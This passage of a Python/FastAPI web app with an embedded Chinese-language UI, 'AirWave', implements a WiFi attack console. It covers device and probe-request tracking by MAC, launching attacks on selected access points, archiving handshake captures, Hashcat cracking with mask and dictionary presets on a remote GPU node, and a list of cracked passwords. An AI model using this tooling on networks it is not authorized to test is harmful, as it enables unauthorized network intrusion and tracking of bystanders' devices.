            "updated_at": lib.get("updated_at", ""), "items": items}


def _library_devices_with_fallback(lib: dict) -> dict:
    """设备档案优先用 devices；旧库没有 devices 时从 AP 客户端补一份。"""
    devices = dict(lib.get("devices") or {})
    for ap in (lib.get("aps") or {}).values():
        if not isinstance(ap, dict):
            continue
        for mac, c in (ap.get("clients") or {}).items():
            key = str(mac).lower()
            if key in devices or not isinstance(c, dict):
                continue
            d = _device_default(key, c.get("last_seen") or c.get("sta_last_seen") or "")
            d["vendor"] = c.get("vendor", "")
            d["first_seen"] = c.get("first_seen") or c.get("sta_first_seen") or ""
            d["last_seen"] = c.get("last_seen") or c.get("sta_last_seen") or ""
            d["sta_first_seen"] = c.get("sta_first_seen", "")
            d["sta_last_seen"] = c.get("sta_last_seen", "")
            d["seen"] = c.get("seen", 0)
            d["best_rssi"] = c.get("best_rssi")
            d["last_rssi"] = c.get("last_rssi")
            d["packets"] = c.get("packets", 0)
            d["is_random"] = bool(c.get("is_random"))
            d["association"] = "associated"
            d["current_bssid"] = ap.get("bssid", "")
            d["current_essid"] = ap.get("essid", "")
            d["last_bssid"] = ap.get("bssid", "")
            d["last_essid"] = ap.get("essid", "")
            d["last_associated_at"] = c.get("last_seen", "")
            d["association_history"] = [{"at": c.get("last_seen", ""), "state": "associated",
                                        "bssid": ap.get("bssid", ""), "essid": ap.get("essid", "")}]
            d["probed_essids"] = _probe_list(c.get("probed_essids"))
            d["probe_history"] = [
                {"ssid": s, "count": 0, "first_seen": c.get("first_seen", ""), "last_seen": c.get("last_seen", "")}
                for s in d["probed_essids"]
            ]
            d["probe_events"] = []
            devices[key] = d
    for d in devices.values():
        if isinstance(d, dict):
            _apply_device_type(d, d.get("updated_at") or "")
    return devices


@app.get("/api/devices")
async def list_devices(q: str = ""):
    """列出所有设备档案（含已关联与未关联/探测中的设备）。"""
    lib = load_library()
    devices = _library_devices_with_fallback(lib)
    ql = (q or "").strip().lower()
    items = []
    for d in devices.values():
        if not isinstance(d, dict):
            continue
        if ql:
            hay = " ".join([
                str(d.get("mac", "")), str(d.get("vendor", "")),
                str(d.get("current_essid", "")), str(d.get("last_essid", "")),
                " ".join(_probe_list(d.get("probed_essids"))),
            ]).lower()
            if ql not in hay:
                continue
        item = dict(d)
        item["association"] = item.get("association") or "none"
        items.append(item)
    items.sort(key=lambda x: x.get("last_seen", ""), reverse=True)
    return {"ok": True, "count": len(items), "items": items}


@app.get("/api/device")
async def device_detail(mac: str):
    """单个设备档案：当前关联状态 + Probe 历史 + 状态变化。"""
    lib = load_library()
    devices = _library_devices_with_fallback(lib)
    key = (mac or "").strip().lower()
    d = devices.get(key)
    if not isinstance(d, dict):
        # 扫描进行中还没入库时，直接从内存里的 scan_state 生成临时档案
        with state_lock:
            live = scan_state
        now_str = time.strftime("%Y-%m-%d %H:%M:%S")
        started = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(live.get("started_at") or time.time()))
        stations = []
        for s in (live.get("unassociated") or []):
            if isinstance(s, dict) and str(s.get("mac") or "").strip().lower() == key:
                stations.append((s, ""))
        for ap in (live.get("aps") or []):
            for cmac, c in ((ap.get("clients") or {}).items()):
                if str(cmac).strip().lower() == key:
                    c = dict(c)
                    c.setdefault("bssid", ap.get("bssid"))
                    c.setdefault("mac", cmac)
                    c.setdefault("association", "associated")
                    stations.append((c, ap.get("essid") or ""))
        if stations:
            tmp = {}
            for s, essid in stations:
                _upsert_device(tmp, s, essid, started, now_str)
            d = tmp.get(key)
    if not isinstance(d, dict):
        return {"ok": False, "error": "没有这台设备的记录"}
    return {"ok": True, "device": d}


@app.get("/api/library/export")
def library_export():
    lib = load_library()
    stamp = time.strftime("%Y%m%d_%H%M%S")
    out = LIBRARY_DIR / f"airwave_library_{stamp}.json"
    out.write_text(json.dumps(lib, ensure_ascii=False, indent=1), encoding="utf-8")
    return FileResponse(str(out), media_type="application/json", filename=out.name)


@app.post("/api/library/import")
async def library_import(file: UploadFile = File(...)):
    try:
        data = json.loads((await file.read()).decode("utf-8"))
    except Exception as e:
        return {"ok": False, "error": f"JSON 解析失败: {e}"}
    if not isinstance(data, dict) or not isinstance(data.get("aps"), dict):
        return {"ok": False, "error": "格式不对：需要包含 aps 字段"}
    merge_library(data)
    return {"ok": True, "aps": len(load_library()["aps"])}


@app.get("/api/scan/status")
async def scan_status():
    with state_lock:
        return dict(scan_state)


@app.get("/api/scans")
async def list_scans():
    """列出历史扫描记录；未完成的 live 快照也列出来，避免中断后丢数据。"""
    scans = []
    with state_lock:
        active_scan_id = scan_state.get("scan_id")
        active_status = scan_state.get("status")
    for f in sorted(SCANS_DIR.glob("scan_*.json"), key=lambda x: x.stat().st_mtime, reverse=True):
        try:
            with open(f, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            is_live = f.name.endswith(".live.json")
            if is_live and f.with_name(f.name.replace(".live.json", ".json")).exists():
                continue  # 最终文件已写成，live 是残留，不要重复列一条
            status = str(data.get("status") or ("finished" if not is_live else "interrupted"))
            if is_live:
                status = "running" if (data.get("scan_id") == active_scan_id and active_status == "scanning") else "interrupted"
            scans.append({
                "filename": f.name,
                "scan_id": data.get("scan_id") or f.name.replace("scan_", "").replace(".live.json", "").replace(".json", ""),
                "status": status,
                "live": is_live,
                "timestamp": data.get("timestamp", ""),
                "started_at": data.get("started_at", ""),
                "ended_at": data.get("ended_at", ""),
                "last_saved_at": data.get("last_saved_at", ""),
                "duration": data.get("duration", 0),
                "ap_count": data.get("ap_count", 0),
                "size_kb": round(f.stat().st_size / 1024, 1),
            })
        except Exception:
            continue
    return {"scans": scans}


@app.get("/api/scans/{filename}")
async def load_scan(filename: str):
    """加载历史扫描结果到当前状态"""
    global scan_state
    safe_name = os.path.basename(filename)
    fpath = SCANS_DIR / safe_name
    if not fpath.exists():
        return {"ok": False, "error": "扫描记录不存在"}
    try:
        with open(fpath, "r", encoding="utf-8") as f:
            data = json.load(f)
        with state_lock:
            scan_state = {
                "status": "done",
                "aps": data.get("aps", []),
                "unassociated": data.get("unassociated", []),
                "started_at": None,
                "duration": data.get("duration", 0),
                "source": "loaded",
                "loaded_timestamp": data.get("timestamp", ""),
                "scan_file": safe_name,
                "scan_id": data.get("scan_id", ""),
                "ended_at": data.get("ended_at", ""),
                "last_autosave_at": data.get("last_saved_at", ""),
            }
        return {"ok": True, "ap_count": len(data.get("aps", [])),
                "unassociated_count": len(data.get("unassociated", []))}
    except Exception as e:
        return {"ok": False, "error": str(e)}


@app.delete("/api/scans/{filename}")
async def delete_scan(filename: str):
    """删除历史扫描记录"""
    safe_name = os.path.basename(filename)
    fpath = SCANS_DIR / safe_name
    if fpath.exists():
        fpath.unlink()
    return {"ok": True}


@app.post("/api/attack/start")
async def start_attack(attack: AttackModel):
    params = attack.dict()
    t = threading.Thread(target=run_attack, args=(attack.bssid, attack.channel, attack.essid, params), daemon=True)
    t.start()
    return {"ok": True}


class AssetAttackModel(BaseModel):
    filename: str
    mode: str = "mask"
    mask: str = ""
    charset: str = ""
    dictionary: str = ""
    workload: int = 2
    device: int = 2
    force: bool = True
    hash_mode: str = "22000"


@app.post("/api/attack/from_asset")
async def attack_from_asset(req: AssetAttackModel):
    params = req.dict()
    t = threading.Thread(target=run_attack_from_asset, args=(req.filename, params), daemon=True)
    t.start()
    return {"ok": True}


# ---- 字典 ----
@app.get("/api/wordlists")
async def get_wordlists():
    cfg = load_config()
    if not cfg.get("windows_host") or not cfg.get("windows_user"):
        return {"ok": False, "error": "未配置 Windows 计算节点", "files": []}
    try:
        files = list_wordlists(cfg)
        return {"ok": True, "dir": _wordlist_dir(cfg), "files": files}
    except Exception as e:
        return {"ok": False, "error": str(e)[:200], "files": []}


class WordlistFilterModel(BaseModel):
    name: str
    length: int = 8
    charset: str = "lower_digit"


@app.post("/api/wordlists/filter")
async def filter_wordlist_api(req: WordlistFilterModel):
    cfg = load_config()
    if not cfg.get("windows_host") or not cfg.get("windows_user"):
        return {"ok": False, "error": "未配置 Windows 计算节点"}
    try:
        return filter_wordlist(cfg, req.name, req.length, req.charset)
    except subprocess.TimeoutExpired:
        return {"ok": False, "error": "过滤超时（字典可能过大）"}
    except Exception as e:
        return {"ok": False, "error": str(e)[:200]}


@app.get("/api/attack/status")
async def attack_status():
    with state_lock:
        return dict(attack_state)


@app.get("/api/known")
async def get_known():
    return load_known()


@app.delete("/api/known/{bssid}")
async def delete_known(bssid: str):
    known = load_known()
    known = [k for k in known if k["bssid"].lower() != bssid.lower()]
    save_known(known)
    return {"ok": True}


# ---- 资产管理 ----
@app.get("/api/assets")
async def list_assets():
    files = []
    for f in sorted(ASSETS_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if f.is_file() and f.suffix in (".cap", ".hc22000", ".pcap"):
            st = f.stat()
            ftype = "哈希文件" if f.suffix == ".hc22000" else "抓包文件"
            files.append({
                "name": f.name,
                "size": st.st_size,
                "size_human": f"{st.st_size/1024:.1f} KB" if st.st_size < 1024*1024 else f"{st.st_size/1024/1024:.2f} MB",
                "type": ftype,
                "modified": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(st.st_mtime)),
            })
    return files


@app.get("/api/assets/{filename}")
async def download_asset(filename: str):
    # 防止路径遍历
    safe_name = os.path.basename(filename)
    fpath = ASSETS_DIR / safe_name
    if not fpath.exists():
        return {"error": "文件不存在"}
    return FileResponse(str(fpath), filename=safe_name)


@app.delete("/api/assets/{filename}")
async def delete_asset(filename: str):
    safe_name = os.path.basename(filename)
    fpath = ASSETS_DIR / safe_name
    if fpath.exists():
        fpath.unlink()
        return {"ok": True}
    return {"ok": False, "error": "文件不存在"}


# ============================================================
# 前端页面
# ============================================================
HTML_PAGE = r"""
<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>AirWave v0.6.10</title>
<style>
@font-face {
  font-family: 'JetBrains Mono';
  src: url('/fonts/JetBrainsMono-Regular.woff2') format('woff2');
  font-weight: 400;
  font-style: normal;
  font-display: swap;
}
@font-face {
  font-family: 'JetBrains Mono';
  src: url('/fonts/JetBrainsMono-Medium.woff2') format('woff2');
  font-weight: 500;
  font-style: normal;
  font-display: swap;
}
@font-face {
  font-family: 'JetBrains Mono';
  src: url('/fonts/JetBrainsMono-Bold.woff2') format('woff2');
  font-weight: 700;
  font-style: normal;
  font-display: swap;
}
:root {
  --bg: #0d1117;
  --bg2: #161b22;
  --bg3: #1c2128;
  --border: #30363d;
  --text: #e6edf3;
  --text2: #8b949e;
  --accent: #58a6ff;
  --accent2: #1f6feb;
  --green: #3fb950;
  --red: #f85149;
  --yellow: #d29922;
  --purple: #bc8cff;
  --font-latin: 'JetBrains Mono', 'Cascadia Code', 'Cascadia Mono', 'Fira Code', 'SFMono-Regular', Consolas, 'Liberation Mono';
  --font-code: var(--font-latin), monospace;
  --font-ui: var(--font-latin), -apple-system, BlinkMacSystemFont, 'Segoe UI', 'PingFang SC', 'Microsoft YaHei', sans-serif;
}
* { margin:0; padding:0; box-sizing:border-box; }
body {
  font-family: var(--font-ui);
  font-variant-ligatures: none;
  font-feature-settings: "liga" 0, "calt" 0;
  background: var(--bg);
  color: var(--text);
  min-height: 100vh;
}
.header {
  background: var(--bg2);
  border-bottom: 1px solid var(--border);
  padding: 16px 24px;
  display: flex;
  align-items: center;
  justify-content: space-between;
}
.header h1 {
  font-size: 20px;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 10px;
}
.header h1 .dot {
  width: 10px; height: 10px;
  background: var(--green);
  border-radius: 50%;
  box-shadow: 0 0 8px var(--green);
}
.tabs {
  display: flex;
  gap: 4px;
}
.tab {
  padding: 8px 16px;
  border-radius: 6px;
  cursor: pointer;
  font-size: 14px;
  color: var(--text2);
  transition: all 0.15s;
  border: none;
  background: transparent;
}
.tab:hover { background: var(--bg3); color: var(--text); }
.tab.active { background: var(--accent2); color: #fff; }
.container { max-width: 1200px; margin: 0 auto; padding: 24px; }
.panel { display: none; }
.panel.active { display: block; }
.card {
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 12px;
  padding: 20px;
  margin-bottom: 16px;
}
.card-title {
  font-size: 16px;
  font-weight: 600;
  margin-bottom: 16px;
  display: flex;
  align-items: center;
  gap: 8px;
}
.btn {
  padding: 10px 20px;
  border-radius: 8px;
  border: none;
  cursor: pointer;
  font-size: 14px;
  font-weight: 500;
  transition: all 0.15s;
  display: inline-flex;
  align-items: center;
  gap: 8px;
}
.btn-primary { background: var(--accent2); color: #fff; }
.btn-primary:hover { background: #388bfd; }
.btn-primary:disabled { background: var(--bg3); color: var(--text2); cursor: not-allowed; }
.btn-danger { background: var(--red); color: #fff; }
.btn-danger:hover { background: #ff7b72; }
.btn-ghost { background: var(--bg3); color: var(--text); border: 1px solid var(--border); }
.btn-ghost:hover { background: var(--border); }
.btn-sm { padding: 6px 12px; font-size: 12px; }
table {
  width: 100%;
  border-collapse: collapse;
  font-size: 13px;
}
th {
  text-align: left;
  padding: 10px 12px;
  color: var(--text2);
  font-weight: 500;
  border-bottom: 1px solid var(--border);
  font-size: 12px;
  text-transform: uppercase;
  letter-spacing: 0.5px;
}
td {
  padding: 10px 12px;
  border-bottom: 1px solid var(--border);
}
tr:hover { background: var(--bg3); }
.signal-bar {
  display: inline-flex;
  align-items: flex-end;
  gap: 2px;
  height: 16px;
}
.signal-bar span {
  width: 3px;
  background: var(--border);
  border-radius: 1px;
}
.signal-bar span.active { background: var(--green); }
.badge {
  display: inline-block;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  font-weight: 500;
}
.badge-green { background: rgba(63,185,80,0.15); color: var(--green); }
.badge-red { background: rgba(248,81,73,0.15); color: var(--red); }
.badge-yellow { background: rgba(210,153,34,0.15); color: var(--yellow); }
.badge-blue { background: rgba(88,166,255,0.15); color: var(--accent); }
.badge-purple { background: rgba(188,140,255,0.15); color: var(--purple); }
.status-box {
  padding: 12px 16px;
  border-radius: 8px;
  font-size: 14px;
  margin-bottom: 16px;
  display: flex;
  align-items: center;
  gap: 10px;
}
.status-idle { background: var(--bg3); color: var(--text2); }
.status-running { background: rgba(88,166,255,0.1); color: var(--accent); border: 1px solid rgba(88,166,255,0.3); }
.status-success { background: rgba(63,185,80,0.1); color: var(--green); border: 1px solid rgba(63,185,80,0.3); }
.status-failed { background: rgba(248,81,73,0.1); color: var(--red); border: 1px solid rgba(248,81,73,0.3); }
.spinner {
  width: 16px; height: 16px;
  border: 2px solid var(--border);
  border-top-color: var(--accent);
  border-radius: 50%;
  animation: spin 0.8s linear infinite;
}
@keyframes spin { to { transform: rotate(360deg); } }
.log-box {
  background: #000;
  border: 1px solid var(--border);
  border-radius: 8px;
  padding: 16px;
  font-family: var(--font-code);
  font-size: 12px;
  line-height: 1.6;
  max-height: 400px;
  overflow-y: auto;
  color: #c9d1d9;
}
.log-box .log-time { color: var(--text2); }
.result-card {
  background: linear-gradient(135deg, rgba(63,185,80,0.1), rgba(63,185,80,0.05));
  border: 1px solid rgba(63,185,80,0.3);
  border-radius: 12px;
  padding: 24px;
  text-align: center;
}
.result-card .ssid { font-size: 18px; font-weight: 600; margin-bottom: 8px; }
.result-card .password {
  font-size: 36px;
  font-weight: 700;
  color: var(--green);
  font-family: var(--font-code);
  letter-spacing: 4px;
  margin: 16px 0;
}
.result-card .meta { color: var(--text2); font-size: 13px; }
.form-grid {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 16px;
}
.form-group { display: flex; flex-direction: column; gap: 6px; }
.form-group label {
  font-size: 12px;
  color: var(--text2);
  font-weight: 500;
}
.form-group input, .form-group select {
  padding: 10px 12px;
  background: var(--bg);
  border: 1px solid var(--border);
  border-radius: 8px;
  color: var(--text);
  font-size: 14px;
  outline: none;
  transition: border-color 0.15s;
}
.form-group input:focus { border-color: var(--accent); }
.form-group.full { grid-column: 1 / -1; }
.known-grid {
  display: grid;
  grid-template-columns: repeat(auto-fill, minmax(280px, 1fr));
  gap: 16px;
}
.known-card {
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 12px;
  padding: 20px;
  position: relative;
}
.known-card .k-ssid { font-size: 16px; font-weight: 600; margin-bottom: 4px; }
.known-card .k-bssid { font-size: 11px; color: var(--text2); font-family: var(--font-code); margin-bottom: 12px; }
.known-card .k-password {
  font-size: 22px;
  font-weight: 700;
  color: var(--green);
  font-family: var(--font-code);
  letter-spacing: 2px;
}
.known-card .k-meta { font-size: 11px; color: var(--text2); margin-top: 8px; }
.known-card .k-del {
  position: absolute;
  top: 12px; right: 12px;
  background: none;
  border: none;
  color: var(--text2);
  cursor: pointer;
  font-size: 16px;
  padding: 4px;
}
.known-card .k-del:hover { color: var(--red); }
.link-btn {
  background: none;
  border: none;
  color: var(--accent);
  cursor: pointer;
  padding: 0;
  font-family: var(--font-code);
  font-size: 11px;
  text-decoration: underline;
  text-underline-offset: 2px;
}
.link-btn:hover { color: #79c0ff; }
.modal-overlay {
  position: fixed;
  inset: 0;
  background: rgba(0, 0, 0, 0.68);
  display: none;
  align-items: center;
  justify-content: center;
  z-index: 9999;
  padding: 16px;
}
.modal-overlay.open { display: flex; }
.modal-card {
  width: 100%;
  max-width: 920px;
  max-height: 90vh;
  overflow-y: auto;
  background: var(--bg2);
  border: 1px solid var(--border);
  border-radius: 14px;
  padding: 18px;
  box-shadow: 0 18px 60px rgba(0, 0, 0, 0.55);
}
.modal-head {
  display: flex;
  align-items: flex-start;
  gap: 10px;
  flex-wrap: wrap;
  margin-bottom: 14px;
}
.modal-head .modal-title { font-size: 16px; font-weight: 600; }
.modal-close {
  margin-left: auto;
  background: var(--bg3);
  border: 1px solid var(--border);
  color: var(--text2);
  border-radius: 8px;
  width: 34px;
  height: 34px;
  cursor: pointer;
  font-size: 18px;
  line-height: 1;
}
.detail-section {
  border-top: 1px solid var(--border);
  padding-top: 14px;
  margin-top: 14px;
}
.detail-section h4 {
  font-size: 13px;
  font-weight: 600;
  margin-bottom: 8px;
  display: flex;
  align-items: center;
  gap: 8px;
  flex-wrap: wrap;
}
.detail-note {
  font-size: 11px;
  line-height: 1.7;
  color: var(--text3);
  background: var(--bg3);
  border-left: 3px solid var(--border);
  padding: 8px 10px;
  border-radius: 0 6px 6px 0;
  margin-bottom: 8px;
}
.detail-note.warn {
  color: #fbbf24;
  border-left-color: #f59e0b;
  background: rgba(245, 158, 11, 0.08);
}
.detail-note.ok {
  color: #4ade80;
  border-left-color: #22c55e;
  background: rgba(34, 197, 94, 0.08);
}
.detail-kv {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
  gap: 8px 14px;
  font-size: 12px;
  color: var(--text2);
}
.detail-kv b { color: var(--text); font-weight: 500; }
.empty-state {
  text-align: center;
  padding: 48px 24px;
  color: var(--text2);
}
.empty-state .icon { font-size: 48px; margin-bottom: 16px; opacity: 0.5; }
.progress-bar {
  width: 100%;
  height: 4px;
  background: var(--bg3);
  border-radius: 2px;
  overflow: hidden;
  margin-top: 8px;
}
.progress-bar .fill {
  height: 100%;
  background: var(--accent);
  border-radius: 2px;
  transition: width 0.3s;
}
.footer {
  text-align: center;
  padding: 24px;
  color: var(--text2);
  font-size: 12px;
}

/* ============================================================
   PocketTerm35 适配：3.5" 640×480 触屏 + 物理键盘
   - 触控目标 ≥ 36px，按下有反馈
   - 小屏压缩边距/字号，表格可横向滑动
   ============================================================ */
button, .tab, .btn, .btn-sm { touch-action: manipulation; -webkit-user-select: none; user-select: none; }
.btn:active, .btn-sm:active, .tab:active {
  transform: translateY(1px);
  filter: brightness(0.88);
}
@media (hover: none) {
  .tab:hover { background: transparent; color: var(--text2); }
  .tab.active:hover { background: var(--accent2); color: #fff; }
  .btn-primary:hover { background: var(--accent2); }
  .btn-danger:hover { background: var(--red); }
  .btn-ghost:hover { background: var(--bg3); }
  tr:hover { background: transparent; }
}
@media (max-width: 760px) {
  .header { padding: 7px 10px; gap: 6px; flex-wrap: wrap; }
  .header h1 { font-size: 15px; gap: 6px; white-space: nowrap; }
  .header h1 .dot { width: 8px; height: 8px; }
  .tabs { flex: 1 1 auto; justify-content: flex-end; flex-wrap: wrap; gap: 3px; }
  .tab {
    padding: 7px 9px;
    font-size: 12px;
    min-height: 36px;
    border-radius: 6px;
  }
  .container { padding: 8px; max-width: 100%; }
  .card { padding: 10px; border-radius: 10px; margin-bottom: 10px; overflow-x: auto; }
  .card-title { font-size: 14px; margin-bottom: 10px; gap: 6px; }
  table { font-size: 11.5px; }
  th {
    padding: 6px 6px;
    font-size: 10.5px;
    letter-spacing: 0;
    white-space: nowrap;
  }
  td { padding: 6px 6px; white-space: nowrap; }
  td:nth-child(2) { white-space: normal; overflow-wrap: anywhere; max-width: 130px; }
  td .btn-sm, .btn-sm { padding: 7px 10px; min-height: 34px; font-size: 12px; }
  .btn { padding: 9px 13px; min-height: 40px; font-size: 13px; }
  .status-box { padding: 8px 10px; font-size: 12px; margin-bottom: 10px; gap: 8px; }
  .form-grid { grid-template-columns: 1fr; gap: 10px; }
  .form-group label { font-size: 11px; }
  .form-group input, .form-group select {
    padding: 8px 10px;
    font-size: 16px; /* 避免触屏聚焦时缩放 */
  }
  .log-box { padding: 10px; font-size: 11px; max-height: 240px; }
  .result-card { padding: 14px; }
  .result-card .ssid { font-size: 15px; }
  .result-card .password { font-size: 24px; letter-spacing: 2px; margin: 10px 0; }
  .result-card .meta { font-size: 11.5px; }
  .known-grid { grid-template-columns: 1fr; gap: 10px; }
  .known-card { padding: 12px; }
  .known-card .k-ssid { font-size: 14px; }
  .known-card .k-password { font-size: 18px; }
  .known-card .k-del { top: 8px; right: 8px; font-size: 18px; padding: 6px 8px; }
  .empty-state { padding: 24px 12px; }
  .empty-state .icon { font-size: 32px; margin-bottom: 8px; }
  .footer { padding: 12px; font-size: 11px; }
  .badge { font-size: 10px; padding: 2px 6px; }
}
@media (max-height: 520px) {
  .header { padding: 5px 8px; }
  .tab { min-height: 32px; padding: 5px 9px; }
  .container { padding: 6px; }
  .card { padding: 8px; margin-bottom: 8px; }
  .empty-state { padding: 16px 12px; }
}
</style>
</head>
<body>

<div class="header">
  <h1><span class="dot"></span> AirWave <span style="font-size:12px; font-weight:400; color:var(--text2); font-family:var(--font-code);">v0.6.10</span></h1>
  <div class="tabs">
    <button class="tab active" onclick="switchTab('scan')">扫描</button>
    <button class="tab" onclick="switchTab('assets')">资产</button>
    <button class="tab" onclick="switchTab('attack')">攻击</button>
    <button class="tab" onclick="switchTab('known')">已知 WiFi</button>
    <button class="tab" onclick="switchTab('library')">资源库</button>
    <button class="tab" onclick="switchTab('config')">配置</button>
    <button class="tab" onclick="switchTab('about')">About</button>
  </div>
</div>

<div class="container">

  <!-- 扫描面板 -->
  <div id="panel-scan" class="panel active">
    <div class="card">
      <div class="card-title">
        <span>周围 WiFi 扫描</span>
      </div>
      <div id="scan-status" class="status-box status-idle">
        <span>就绪，点击下方按钮开始扫描</span>
      </div>
      <div style="display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
        <button id="scan-btn" class="btn btn-primary" onclick="toggleScan()">扫描一次（45 秒）</button>
        <button id="scan-cont-btn" class="btn btn-ghost" onclick="continueScan()">继续扫描（不停）</button>
        <button class="btn btn-ghost" onclick="toggleScanHistory()" style="font-size:13px;">📂 历史扫描 (<span id="history-count">0</span>)</button>
        <span style="color:var(--text2); font-size:13px;" id="scan-info"></span>
      </div>
      <div id="scan-history" style="display:none; margin-top:16px; padding-top:16px; border-top:1px solid var(--border);">
        <div style="font-size:13px; color:var(--text2); margin-bottom:10px; font-weight:500;">历史扫描记录（点击加载，无需重新扫描）</div>
        <div id="history-list" style="display:flex; flex-direction:column; gap:8px;"></div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">AP 列表</div>
      <div id="ap-list">
        <div class="empty-state">
          <div class="icon">📡</div>
          <div>暂无数据，点击「开始扫描」</div>
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>未关联 / 探测中的设备</span>
        <span id="unassoc-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 台</span>
      </div>
      <div class="detail-note warn" style="margin-bottom:10px;">
        这些设备当前<b>没有关联任何 AP</b>，只发 Probe Request 在寻找 WiFi。下面的 SSID 是它们在找的网络，<b>不是当前连接</b>。
      </div>
      <div id="unassoc-list">
        <div class="empty-state" style="padding:24px;">
          <div>本次扫描还没有捕获到未关联设备</div>
        </div>
      </div>
    </div>
  </div>

  <!-- 资产面板 -->
  <div id="panel-assets" class="panel">
    <div class="card">
      <div class="card-title">
        <span>捕获文件资产</span>
        <span style="margin-left:auto; font-size:12px; color:var(--text2); font-weight:normal;">抓包和哈希文件自动归档，可离线手动跑 Hashcat</span>
      </div>
      <div style="display:flex; gap:12px; align-items:center; margin-bottom:16px;">
        <button class="btn btn-ghost btn-sm" onclick="loadAssets()">刷新列表</button>
        <span style="color:var(--text2); font-size:12px;">.cap = 原始抓包 / .hc22000 = Hashcat 哈希</span>
      </div>
      <div id="assets-list">
        <div class="empty-state">
          <div class="icon">📁</div>
          <div>暂无资产文件，攻击成功后自动归档</div>
        </div>
      </div>
    </div>
  </div>

  <!-- 攻击面板 -->
  <div id="panel-attack" class="panel">
    <div class="card">
      <div class="card-title">攻击目标</div>
      <div id="attack-target" style="margin-bottom:16px; color:var(--text2);">
        尚未选择目标，请在「扫描」页面点击 AP 的「攻击」按钮
      </div>
      <div id="attack-status" class="status-box status-idle">
        <span>等待开始</span>
      </div>
      <div style="display:flex; gap:12px; margin-top:16px;">
        <button id="attack-btn" class="btn btn-primary" onclick="startAttack()" disabled>开始攻击</button>
      </div>
    </div>

    <div class="card">
      <div class="card-title">破解参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>攻击模式</label>
          <select id="attack-mode" onchange="onAttackModeChange()">
            <option value="mask">掩码暴力 (-a 3)</option>
            <option value="dict">字典攻击 (-a 0)</option>
            <option value="hybrid6">字典 + 掩码 (-a 6)</option>
            <option value="hybrid7">掩码 + 字典 (-a 7)</option>
          </select>
        </div>
        <div class="form-group">
          <label>哈希模式 (-m)</label>
          <input id="attack-hashmode" value="22000">
        </div>
      </div>

      <div id="mask-group">
        <div class="form-grid" style="margin-top:16px;">
          <div class="form-group">
            <label>掩码预设</label>
            <select id="attack-mask-preset" onchange="applyAttackMaskPreset()">
              <option value="">自定义</option>
              <option value="?d?d?d?d?d?d?d?d">8位纯数字</option>
              <option value="?l?l?l?l?l?l?l?l">8位小写字母</option>
              <option value="?l?l?l?l?l?l?l?d">8位小写+数字</option>
              <option value="?u?l?l?l?l?l?l?d">8位首大写+小写+数字</option>
              <option value="?h?h?h?h?h?h?h?h">8位十六进制</option>
              <option value="?d?d?d?d?d?d?d?d?d?d?d">手机号 11 位</option>
            </select>
          </div>
          <div class="form-group">
            <label>掩码</label>
            <input id="attack-mask" value="?d?d?d?d?d?d?d?d">
          </div>
          <div class="form-group full">
            <label>自定义字符集 (-1，可留空)</label>
            <input id="attack-charset" placeholder="例如 ?l?d?s">
          </div>
        </div>
      </div>

      <div id="dict-group" style="display:none; margin-top:16px;">
        <div class="form-grid">
          <div class="form-group">
            <label>字典文件（位于 Windows wordlists 目录）</label>
            <div style="display:flex; gap:8px;">
              <select id="attack-dict" style="flex:1;"></select>
              <button class="btn btn-ghost btn-sm" onclick="loadWordlists()">刷新</button>
            </div>
          </div>
          <div class="form-group">
            <label>按长度预切分（可选，跑得更快）</label>
            <div style="display:flex; gap:8px; align-items:center;">
              <input id="dict-len" type="number" value="8" style="width:72px;">
              <select id="dict-charset" style="flex:1;">
                <option value="digit">纯数字</option>
                <option value="lower">纯小写</option>
                <option value="lower_digit">小写+数字</option>
                <option value="upper_lower_digit">大小写+数字</option>
                <option value="lower_upper_digit_symbol">含符号</option>
                <option value="any">不限字符</option>
              </select>
            </div>
          </div>
        </div>
        <div style="margin-top:12px; display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
          <button class="btn btn-ghost btn-sm" onclick="filterWordlist()">预切分并应用</button>
          <span id="dict-filter-info" style="font-size:12px; color:var(--text2);"></span>
        </div>
      </div>

      <div class="form-grid" style="margin-top:16px;">
        <div class="form-group">
          <label>负载类型 (-w)</label>
          <select id="attack-workload">
            <option value="1">1 低（桌面不卡）</option>
            <option value="2" selected>2 经济</option>
            <option value="3">3 默认</option>
            <option value="4">4 极限（GPU 满载）</option>
          </select>
        </div>
        <div class="form-group">
          <label>设备类型 (-D)</label>
          <select id="attack-device">
            <option value="1">1 CPU</option>
            <option value="2" selected>2 GPU (CUDA)</option>
            <option value="3">3 GPU (OpenCL)</option>
            <option value="0">0 自动</option>
          </select>
        </div>
        <div class="form-group">
          <label>其他</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;padding-top:6px;">
            <input type="checkbox" id="attack-force" checked style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">--force（忽略告警，SSH 非交互会话必需）</span>
          </label>
        </div>
      </div>
      <div id="attack-progress" style="display:none; margin-top:16px;">
        <div class="progress-bar"><div class="fill" id="attack-progress-fill" style="width:0%"></div></div>
        <div id="attack-progress-text" style="font-size:12px;color:var(--text2);margin-top:6px;font-family:var(--font-code);"></div>
      </div>
    </div>

    <div class="card">
      <div class="card-title">实时日志</div>
      <div id="attack-log" class="log-box">等待攻击开始...</div>
    </div>
    <div id="attack-result"></div>
  </div>

  <!-- 已知 WiFi 面板 -->
  <div id="panel-known" class="panel">
    <div class="card">
      <div class="card-title">已破解 WiFi 列表</div>
      <div id="known-list" class="known-grid"></div>
    </div>
  </div>

  <!-- WiFi 资源库 -->
  <div id="panel-library" class="panel">
    <div class="card">
      <div class="card-title">
        <span>WiFi 资源库</span>
